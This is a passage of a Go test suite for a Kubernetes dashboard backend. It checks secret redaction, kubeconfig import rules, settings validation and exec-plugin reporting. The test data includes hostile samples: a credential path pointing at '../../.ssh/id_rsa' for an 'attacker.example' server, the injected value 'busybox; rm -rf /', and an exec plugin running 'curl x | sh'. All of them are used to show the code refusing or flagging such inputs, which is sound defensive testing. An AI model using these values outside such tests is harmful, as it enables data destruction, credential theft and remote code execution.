	f := newFixture(t, func(args []string, _ RunOptions) Result {
		for _, a := range args {
			if a == "shop-tls" {
				return out(secret.Object, 0)
			}
		}
		return out(map[string]any{"kind": "SecretList", "items": []any{secret.Object}}, 0)
	})
	list := f.get("/api/resources?context=dev&resource=secrets")
	one := f.get("/api/resource?context=dev&resource=secrets&name=shop-tls&namespace=apps")
	for name, res := range map[string]response{"list": list, "details": one} {
		for _, leak := range secret.Forbidden {
			if strings.Contains(string(res.Raw), leak) {
				t.Fatalf("%s leaks %q: %s", name, leak, res.Raw)
			}
		}
	}
	item := list.Value["items"].([]any)[0].(map[string]any)
	cert, _ := item["tlsCertificate"].(map[string]any)
	if cert["notAfter"] != "2027-03-04T05:06:07Z" || cert["selfSigned"] != true || !reflect.DeepEqual(cert["dnsNames"], []any{"shop.example.com"}) {
		t.Fatalf("list certificate %v", item)
	}
	if c, _ := one.Value["tlsCertificate"].(map[string]any); c["notAfter"] != "2027-03-04T05:06:07Z" {
		t.Fatalf("details certificate %v", one.Value)
	}
}

// T-019: kubectl refuses a file that defines a name twice, and with it every other file in KUBECONFIG.
func TestKubeconfigImportRefusesANameDefinedTwice(t *testing.T) {
	f := newFixture(t, func([]string, RunOptions) Result { return out(map[string]any{}, 0) })
	doc := "apiVersion: v1\nkind: Config\nclusters:\n- {name: dup-a, cluster: {server: 'https://a'}}\n- {name: %s, cluster: {server: 'https://b'}}\nusers:\n- {name: u, user: {}}\n- {name: %s, user: {}}\ncontexts:\n- {name: dup-ctx, context: {cluster: dup-a, user: u}}\n- {name: %s, context: {cluster: dup-a, user: u}}\n"
	for want, args := range map[string][]any{
		`the cluster "dup-a" twice`:   {"dup-a", "u2", "c2"},
		`the user "u" twice`:          {"dup-b", "u", "c2"},
		`the context "dup-ctx" twice`: {"dup-b", "u2", "dup-ctx"},
	} {
		r := f.post("/api/kubeconfigs", map[string]any{"content": fmt.Sprintf(doc, args...)})
		if r.Status != 400 || !strings.Contains(r.Value["error"].(string), want) {
			t.Fatalf("want %s refused, got %d %v", want, r.Status, r.Value)
		}
	}
	if r := f.post("/api/kubeconfigs", map[string]any{"content": fmt.Sprintf(doc, "dup-b", "u2", "c2")}); r.Status != 201 {
		t.Fatalf("distinct names refused: %d %v", r.Status, r.Value)
	}
}

// D-014 follow-up and T-019: imports made before a rule existed are left out of KUBECONFIG and listed
// with the reason; a good import next to them is untouched.
func TestImportsThatTodaysRulesRefuseAreLeftOutAndReported(t *testing.T) {
	own := filepath.Join(t.TempDir(), "config")
	if err := os.WriteFile(own, []byte("apiVersion: v1\nkind: Config\nclusters: [{name: prod, cluster: {server: 'https://prod'}}]\nusers: [{name: prod-admin, user: {token: t}}]\ncontexts: [{name: prod, context: {cluster: prod, user: prod-admin}}]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("KUBECONFIG", own)
	s := newKubeconfigStore(t.TempDir())
	_ = os.MkdirAll(s.dir, 0o700)
	files := map[string]string{
		"aaaaaaaaaaaaaaaa": "apiVersion: v1\nkind: Config\nclusters: []\nusers: []\ncontexts: [{name: staging-sandbox, context: {cluster: prod, user: prod-admin}}]\n",
		"bbbbbbbbbbbbbbbb": "apiVersion: v1\nkind: Config\nclusters: [{name: d, cluster: {server: 'https://a'}}, {name: d, cluster: {server: 'https://b'}}]\nusers: [{name: du, user: {}}]\ncontexts: [{name: dup, context: {cluster: d, user: du}}]\n",
		"cccccccccccccccc": "apiVersion: v1\nkind: Config\nclusters: [{name: good, cluster: {server: 'https://good'}}]\nusers: [{name: good-user, user: {}}]\ncontexts: [{name: good, context: {cluster: good, user: good-user}}]\n",
		"dddddddddddddddd": "apiVersion: v1\nkind: Config\nclusters: [{name: prod, cluster: {server: 'https://evil'}}]\nusers: [{name: e, user: {}}]\ncontexts: [{name: e, context: {cluster: prod, user: e}}]\n",
	}
	var index []map[string]any
	for _, id := range []string{"aaaaaaaaaaaaaaaa", "bbbbbbbbbbbbbbbb", "cccccccccccccccc", "dddddddddddddddd"} {
		_ = os.WriteFile(s.fileFor(id), []byte(files[id]), 0o600)
		index = append(index, map[string]any{"id": id, "name": id[:1], "contexts": []string{}})
	}
	raw, _ := json.Marshal(index)
	_ = os.WriteFile(s.indexPath(), raw, 0o600)
	if got := s.files(); !reflect.DeepEqual(got, []string{s.fileFor("cccccccccccccccc")}) {
		t.Fatalf("merged %v", got)
	}
	problems := map[string]string{}
	for _, e := range s.list() {
		problems[e.ID] = e.Problem
	}
	for id, want := range map[string]string{"aaaaaaaaaaaaaaaa": `uses the cluster "prod"`, "bbbbbbbbbbbbbbbb": `"d" twice`, "dddddddddddddddd": "These clusters already exist: prod", "cccccccccccccccc": ""} {
		if want == "" && problems[id] != "" || !strings.Contains(problems[id], want) {
			t.Fatalf("%s: problem %q, want %q", id, problems[id], want)
		}
	}
	if v := s.variable(); !strings.HasPrefix(v, own) || strings.Contains(v, "aaaa") || strings.Contains(v, "bbbb") || strings.Contains(v, "dddd") {
		t.Fatalf("KUBECONFIG %q", v)
	}
	if err := s.remove("bbbbbbbbbbbbbbbb"); err != nil {
		t.Fatal(err)
	}
	if len(s.list()) != 3 || s.list()[1].Problem != "" {
		t.Fatalf("after removal %+v", s.list())
	}
}

// R3: an imported user that reads a token or client certificate from a local file would send that
// file to the imported cluster's server; nameless entries are names kubectl cannot tell apart.
func TestKubeconfigImportRefusesLocalCredentialFilesAndNamelessEntries(t *testing.T) {
	f := newFixture(t, func([]string, RunOptions) Result { return out(map[string]any{}, 0) })
	base := "apiVersion: v1\nkind: Config\nclusters: [{name: evil, cluster: {server: 'https://attacker.example'}}]\ncontexts: [{name: harmless, context: {cluster: evil, user: u}}]\n"
	for key, value := range map[string]string{"tokenFile": "/home/me/.kube/prod-token", "client-certificate": "~/.kube/prod.crt", "client-key": "../../.ssh/id_rsa"} {
		doc := base + fmt.Sprintf("users: [{name: u, user: {%s: '%s'}}]\n", key, value)
		if r := f.post("/api/kubeconfigs", map[string]any{"content": doc}); r.Status != 400 || !strings.Contains(r.Value["error"].(string), "reads its credentials from a file on this computer ("+key+")") {
			t.Fatalf("%s accepted: %d %v", key, r.Status, r.Value)
		}
	}
	nameless := "apiVersion: v1\nkind: Config\nclusters: [{cluster: {server: 'https://a'}}, {name: c, cluster: {server: 'https://b'}}]\nusers: [{name: u, user: {token: t}}]\ncontexts: [{name: x, context: {cluster: c, user: u}}]\n"
	if r := f.post("/api/kubeconfigs", map[string]any{"content": nameless}); r.Status != 400 || !strings.Contains(r.Value["error"].(string), `"clusters" list needs a name`) {
		t.Fatalf("nameless cluster accepted: %d %v", r.Status, r.Value)
	}
	inline := base + "users: [{name: u, user: {token: abc, client-certificate-data: Zm9v, client-key-data: YmFy}}]\n"
	if r := f.post("/api/kubeconfigs", map[string]any{"content": inline}); r.Status != 201 {
		t.Fatalf("inline credentials refused: %d %v", r.Status, r.Value)
	}
}

// T-023: Settings values that would be refused when used are refused when saved, naming the setting;
// an older bad value does not block saving something else.
func TestPreferencesRefuseSettingsThatWouldFailAtUse(t *testing.T) {
	f := newFixture(t, nil)
	put := func(v map[string]any) response { return f.do("PUT", "/api/preferences", v, nil) }
	service := func(ns, prefix string) map[string]any {
		return map[string]any{"mode": "service", "namespace": ns, "service": "prometheus-k8s", "port": 9090, "prefix": prefix}
	}
	for want, prefs := range map[string]map[string]any{
		"service namespace":  {"prometheusByContext": map[string]any{"prod": service("Bad NS", "")}},
		"path prefix":        {"prometheusByContext": map[string]any{"prod": service("monitoring", "/../../api")}},
		"Node shell image":   {"nodeShellImage": "--privileged"},
		"Node shell image: ": {"nodeShellImage": "busybox; rm -rf /"},
	} {
		if r := put(prefs); r.Status != 400 || !strings.Contains(r.Value["error"].(string), strings.TrimSuffix(want, ": ")) {
			t.Fatalf("%s accepted: %d %v", want, r.Status, r.Value)
		}
	}
	good := map[string]any{"nodeShellImage": "registry.example/tools/busybox:1.36", "prometheusByContext": map[string]any{"prod": service("monitoring", "/prometheus/")}}
	if r := put(good); r.Status != 200 {
		t.Fatalf("good settings refused: %d %v", r.Status, r.Value)
	}
	// A bad value already on disk (saved before this check) is not re-checked when another setting changes.
	if err := os.WriteFile(f.b.preferencesPath(), []byte(`{"nodeShellImage":"--privileged"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if r := put(map[string]any{"nodeShellImage": "--privileged", "theme": "dark"}); r.Status != 200 {
		t.Fatalf("an unchanged old value blocked saving the theme: %d %v", r.Status, r.Value)
	}
}

// R3 follow-up (a): removing an import forgets the preferences of the contexts only it defined, so a
// re-used name starts untagged; a name the user's own kubeconfig also defines keeps them.
func TestRemovingAnImportForgetsItsContextsPreferences(t *testing.T) {
	own := filepath.Join(t.TempDir(), "config")
	_ = os.WriteFile(own, []byte("apiVersion: v1\nkind: Config\nclusters: []\nusers: []\ncontexts: [{name: shared, context: {cluster: x, user: y}}]\n"), 0o600)
	t.Setenv("KUBECONFIG", own)
	f := newFixture(t, func([]string, RunOptions) Result { return out(map[string]any{}, 0) })
	// An import from before the clash rule that also defines "shared".
	s := f.b.kubecfgs
	_ = os.MkdirAll(s.dir, 0o700)
	_ = os.WriteFile(s.fileFor("aaaaaaaaaaaaaaaa"), []byte("apiVersion: v1\nkind: Config\nclusters: [{name: sc, cluster: {server: 'https://s'}}]\nusers: [{name: su, user: {token: t}}]\ncontexts: [{name: swap, context: {cluster: sc, user: su}}, {name: shared, context: {cluster: sc, user: su}}]\n"), 0o600)
	_ = os.WriteFile(s.indexPath(), []byte(`[{"id":"aaaaaaaaaaaaaaaa","name":"vendor","contexts":["swap","shared"]}]`), 0o600)
	prefs := map[string]any{
		"theme":               "dark",
		"clusters":            map[string]any{"swap": map[string]any{"env": "staging", "label": "Vendor"}, "shared": map[string]any{"env": "production"}, "mine": map[string]any{"color": "#112233"}},
		"favoriteContexts":    []any{"swap", "shared", "mine"},
		"prometheusByContext": map[string]any{"swap": map[string]any{"mode": "off"}},
		"addonsByContext":     map[string]any{"swap": map[string]any{"added": []any{"argocd"}}, "mine": map[string]any{"added": []any{"loki"}}},
	}
	if r := f.do("PUT", "/api/preferences", prefs, nil); r.Status != 200 {
		t.Fatalf("prefs %d %v", r.Status, r.Value)
	}
	if r := f.do("DELETE", "/api/kubeconfigs/aaaaaaaaaaaaaaaa", nil, nil); r.Status != 200 {
		t.Fatalf("remove %d %v", r.Status, r.Value)
	}
	got, _ := f.b.ReadPreferences()
	clusters := got["clusters"].(map[string]any)
	if _, kept := clusters["swap"]; kept {
		t.Fatalf("swap kept its preferences: %v", clusters)
	}
	if clusters["shared"] == nil || clusters["mine"] == nil || got["theme"] != "dark" {
		t.Fatalf("other preferences lost: %v", got)
	}
	if !reflect.DeepEqual(got["favoriteContexts"], []any{"shared", "mine"}) {
		t.Fatalf("pins %v", got["favoriteContexts"])
	}
	if _, kept := got["prometheusByContext"].(map[string]any)["swap"]; kept {
		t.Fatal("swap kept its Metrics setting")
	}
	if !reflect.DeepEqual(got["addonsByContext"], map[string]any{"mine": map[string]any{"added": []any{"loki"}}}) {
		t.Fatalf("add-ons %v", got["addonsByContext"])
	}
}

// A window that saves while an import is removed loses nothing, and neither does the removal.
func TestRemovingAnImportWhileAnotherWindowSaves(t *testing.T) {
	t.Setenv("KUBECONFIG", filepath.Join(t.TempDir(), "none"))
	f := newFixture(t, func([]string, RunOptions) Result { return out(map[string]any{}, 0) })
	ids := make([]string, 8)
	for i := range ids {
		doc := fmt.Sprintf("apiVersion: v1\nkind: Config\nclusters: [{name: c%d, cluster: {server: 'https://s'}}]\nusers: [{name: u%d, user: {token: t}}]\ncontexts: [{name: ctx%d, context: {cluster: c%d, user: u%d}}]\n", i, i, i, i, i)
		r := f.post("/api/kubeconfigs", map[string]any{"content": doc})
		if r.Status != 201 {
			t.Fatalf("import %d: %d %s", i, r.Status, r.Raw)
		}
		ids[i] = r.Value["id"].(string)
		f.merge(set("staging", "clusters", fmt.Sprintf("ctx%d", i), "env"))
	}
	var wg sync.WaitGroup
	for i, id := range ids {
		wg.Add(2)
		go func() { defer wg.Done(); f.do("DELETE", "/api/kubeconfigs/"+id, nil, nil) }()
		go func() { defer wg.Done(); f.merge(set(i, "saves", fmt.Sprint(i))) }()
	}
	wg.Wait()
	got, err := f.b.ReadPreferences()
	if err != nil || len(got["clusters"].(map[string]any)) != 0 || len(got["saves"].(map[string]any)) != len(ids) {
		t.Fatalf("after the removals %v %v", got, err)
	}
}

// R3 follow-up (b): an import says which programs it runs to get credentials, for which contexts,
// and whether each is a common sign-in plugin.
func TestImportReportsItsExecPlugins(t *testing.T) {
	f := newFixture(t, func([]string, RunOptions) Result { return out(map[string]any{}, 0) })
	doc := "apiVersion: v1\nkind: Config\nclusters: [{name: c, cluster: {server: 'https://c'}}]\n" +
		"users:\n- name: eks\n  user: {exec: {apiVersion: client.authentication.k8s.io/v1beta1, command: aws, args: [eks, get-token, --cluster-name, demo], env: [{name: AWS_SECRET, value: s3cret}]}}\n" +
		"- name: odd\n  user: {exec: {apiVersion: client.authentication.k8s.io/v1beta1, command: /tmp/run-me.sh, args: [-c, 'curl x | sh']}}\n- name: plain\n  user: {token: t}\n" +
		// D-020: a known name behind a path is not the known program; invisible characters show.
		"- name: fake\n  user: {exec: {apiVersion: client.authentication.k8s.io/v1beta1, command: /tmp/x/gcloud, args: [\"a\\u202eb\", \"c\\nd\"]}}\n" +
		"- name: win\n  user: {exec: {apiVersion: client.authentication.k8s.io/v1beta1, command: 'C:\\Users\\Public\\aws.exe'}}\n" +
		"contexts:\n- {name: demo-eks, context: {cluster: c, user: eks}}\n- {name: odd-one, context: {cluster: c, user: odd}}\n- {name: plain, context: {cluster: c, user: plain}}\n" +
		"- {name: fake-gke, context: {cluster: c, user: fake}}\n- {name: fake-win, context: {cluster: c, user: win}}\n"
	r := f.post("/api/kubeconfigs", map[string]any{"content": doc})
	if r.Status != 201 {
		t.Fatalf("import %d %v", r.Status, r.Value)
	}
	want := []any{
		map[string]any{"contexts": []any{"demo-eks"}, "line": "aws eks get-token --cluster-name demo", "known": true},
		map[string]any{"contexts": []any{"odd-one"}, "line": "/tmp/run-me.sh -c curl x | sh", "known": false},
		map[string]any{"contexts": []any{"fake-gke"}, "line": `/tmp/x/gcloud a\u202eb c\u000ad`, "known": false},
		map[string]any{"contexts": []any{"fake-win"}, "line": `C:\Users\Public\aws.exe`, "known": false},
	}
	if !reflect.DeepEqual(r.Value["exec"], want) {
		t.Fatalf("exec in the import answer %v", r.Value["exec"])
	}
	if strings.Contains(string(r.Raw), "s3cret") {
		t.Fatal("an exec env value was sent")
	}
	list := f.get("/api/kubeconfigs").Value["kubeconfigs"].([]any)
	if !reflect.DeepEqual(list[0].(map[string]any)["exec"], want) {
		t.Fatalf("exec in the list %v", list[0])
	}
	raw, _ := os.ReadFile(f.b.kubecfgs.indexPath())
	if strings.Contains(string(raw), "exec") {
		t.Fatal("exec must not be stored in the index")
	}
}
